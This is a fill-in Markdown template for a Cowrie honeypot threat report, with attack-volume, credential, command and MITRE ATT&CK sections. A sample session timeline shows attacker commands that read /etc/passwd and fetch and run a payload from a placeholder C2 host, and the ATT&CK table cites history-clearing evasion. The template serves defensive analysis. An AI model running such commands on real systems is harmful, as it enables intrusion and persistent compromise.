# Honeypot Threat Report

> **Reporting Period:** `<START_DATE>` — `<END_DATE>`
> **Honeypot Type:** Cowrie SSH/Telnet (medium-interaction)
> **Deployment:** `<VM_PROVIDER>`, `<REGION>`, exposed on ports 22/23
> **Analyst:** `<YOUR_NAME>`
> **Date Prepared:** `<REPORT_DATE>`

---

## Executive Summary

_Write 3–5 sentences summarising the key findings.  Example:_

> Over a `<N>`-day collection window the honeypot recorded **`<TOTAL_SESSIONS>`
> sessions** from **`<UNIQUE_IPS>`** unique source IPs spanning **`<N_COUNTRIES>`
> countries**.  The vast majority of activity was automated credential brute-
> forcing, with a small number of sessions progressing to post-login
> reconnaissance.  `<HIGHLIGHT_1>`.  `<HIGHLIGHT_2>`.

---

## 1. Attack Volume Over Time

_Insert a chart (bar or line) showing sessions per hour/day.  You can
generate this from Splunk:_

```spl
index=honeypot sourcetype=cowrie eventid="cowrie.session.connect"
| timechart span=1h count as sessions
```

**Observations:**
- Peak activity occurred during `<TIME_WINDOW>` (`<TIMEZONE>`).
- `<ANY_SPIKES_OR_LULLS>`.

---

## 2. Top Attackers & Geolocation

| Rank | Source IP        | Connections | Country       | First Seen       | Last Seen        |
|------|------------------|-------------|---------------|------------------|------------------|
| 1    | `<IP_1>`         | `<N>`       | `<COUNTRY_1>` | `<DATETIME>`     | `<DATETIME>`     |
| 2    | `<IP_2>`         | `<N>`       | `<COUNTRY_2>` | `<DATETIME>`     | `<DATETIME>`     |
| 3    | `<IP_3>`         | `<N>`       | `<COUNTRY_3>` | `<DATETIME>`     | `<DATETIME>`     |
| …    | …                | …           | …             | …                | …                |

_Paste from `top_ips.csv` or the analysis script output._

**Observations:**
- `<NOTABLE_IP_PATTERNS>` (e.g., multiple IPs from the same /24, same ASN).
- `<GEOGRAPHIC_CONCENTRATION>`.

---

## 3. Credential Stuffing Analysis

| Rank | Username     | Password       | Attempts |
|------|--------------|----------------|----------|
| 1    | `<USER_1>`   | `<PASS_1>`     | `<N>`    |
| 2    | `<USER_2>`   | `<PASS_2>`     | `<N>`    |
| 3    | `<USER_3>`   | `<PASS_3>`     | `<N>`    |
| …    | …            | …              | …        |

_Paste from `top_credentials.csv`._

**Observations:**
- Common usernames: `root`, `admin`, `ubuntu`, `test`, `user` — typical for
  automated scanners.
- Password patterns: `<OBSERVATIONS>` (e.g., default passwords, vendor
  defaults, dictionary words, empty strings).
- Evidence of credential stuffing (same pairs seen across multiple source IPs):
  `<YES/NO — with examples>`.

---

## 4. Post-Login Activity & TTPs

| Rank | Command                          | Executions |
|------|----------------------------------|------------|
| 1    | `<CMD_1>`                        | `<N>`      |
| 2    | `<CMD_2>`                        | `<N>`      |
| 3    | `<CMD_3>`                        | `<N>`      |
| …    | …                                | …          |

_Paste from `top_commands.csv`._

### MITRE ATT&CK Mapping

| Observed Behaviour                     | Technique ID    | Tactic              |
|----------------------------------------|-----------------|----------------------|
| SSH brute-force login attempts         | T1110.001       | Credential Access    |
| System info discovery (`uname -a`)     | T1082           | Discovery            |
| Download payload (`wget`, `curl`)      | T1105           | Command and Control  |
| Process discovery (`ps`, `top`)        | T1057           | Discovery            |
| File/directory discovery (`ls`, `cat`) | T1083           | Discovery            |
| Persistence (`crontab`, `.bashrc`)     | T1053.003       | Persistence          |
| Defence evasion (`history -c`)         | T1070.003       | Defence Evasion      |

_Remove rows that don't apply; add any you observed._

---

## 5. Highlighted Sessions

### Session A — `<SESSION_ID_A>`

| Field       | Value                        |
|-------------|------------------------------|
| Source IP   | `<IP>`                       |
| Country     | `<COUNTRY>`                  |
| Start Time  | `<DATETIME>`                 |
| Duration    | `<SECONDS>` seconds          |
| Credentials | `<USER>` / `<PASS>`         |

**Timeline:**
```
<HH:MM:SS>  Connected
<HH:MM:SS>  Login: <USER>/<PASS>
<HH:MM:SS>  $ uname -a
<HH:MM:SS>  $ cat /etc/passwd
<HH:MM:SS>  $ wget http://<C2>/payload.sh
<HH:MM:SS>  $ chmod +x payload.sh && ./payload.sh
<HH:MM:SS>  Disconnected
```

**Why this is notable:** `<EXPLAIN — e.g., attempted to download and execute
a remote payload, suggesting automated exploitation rather than manual recon.>`

---

### Session B — `<SESSION_ID_B>`

| Field       | Value                        |
|-------------|------------------------------|
| Source IP   | `<IP>`                       |
| Country     | `<COUNTRY>`                  |
| Start Time  | `<DATETIME>`                 |
| Duration    | `<SECONDS>` seconds          |
| Credentials | `<USER>` / `<PASS>`         |

**Timeline:**
```
<PASTE COMMANDS>
```

**Why this is notable:** `<EXPLAIN>`

---

### Session C — `<SESSION_ID_C>`

| Field       | Value                        |
|-------------|------------------------------|
| Source IP   | `<IP>`                       |
| Country     | `<COUNTRY>`                  |
| Start Time  | `<DATETIME>`                 |
| Duration    | `<SECONDS>` seconds          |
| Credentials | `<USER>` / `<PASS>`         |

**Timeline:**
```
<PASTE COMMANDS>
```

**Why this is notable:** `<EXPLAIN>`

---

## 6. Recommendations

1. **Network segmentation:** Ensure the honeypot VM cannot reach internal
   production networks.  Verify firewall egress rules.
2. **Credential hygiene:** The most-attempted passwords (`<TOP_3>`) are
   common defaults.  Audit your real infrastructure for these.
3. **IOC extraction:** Cross-reference the top source IPs and any downloaded
   payload URLs against threat intel feeds (AbuseIPDB, VirusTotal, OTX).
4. **Continued collection:** `<N>` days of data provides a baseline; extend
   to 2–4 weeks for trend analysis.
5. `<ADDITIONAL_RECOMMENDATION>`.

---

## Appendix

### A. Data Sources
- **Raw logs:** `/home/cowrie/cowrie/var/log/cowrie/cowrie.json`
- **Splunk index:** `honeypot` (sourcetype: `cowrie`)
- **CSV exports:** `output/top_ips.csv`, `output/top_credentials.csv`,
  `output/top_commands.csv`

### B. Collection Metadata
- **VM provider:** `<PROVIDER>`
- **VM region/zone:** `<REGION>`
- **Cowrie version:** `<GIT_COMMIT_OR_TAG>`
- **Collection start:** `<DATETIME>`
- **Collection end:** `<DATETIME>`
- **Total raw events:** `<N>`

### C. How to Reproduce
```bash
# Pull the latest analysis
export SPLUNK_HOST="https://..."
export SPLUNK_PORT="8089"
export SPLUNK_TOKEN="..."
python3 analyze_cowrie.py --earliest "<START>" --latest "<END>" --output-dir ./output
```

---

_Report generated as part of the Honeypot Threat Analysis Pipeline project._
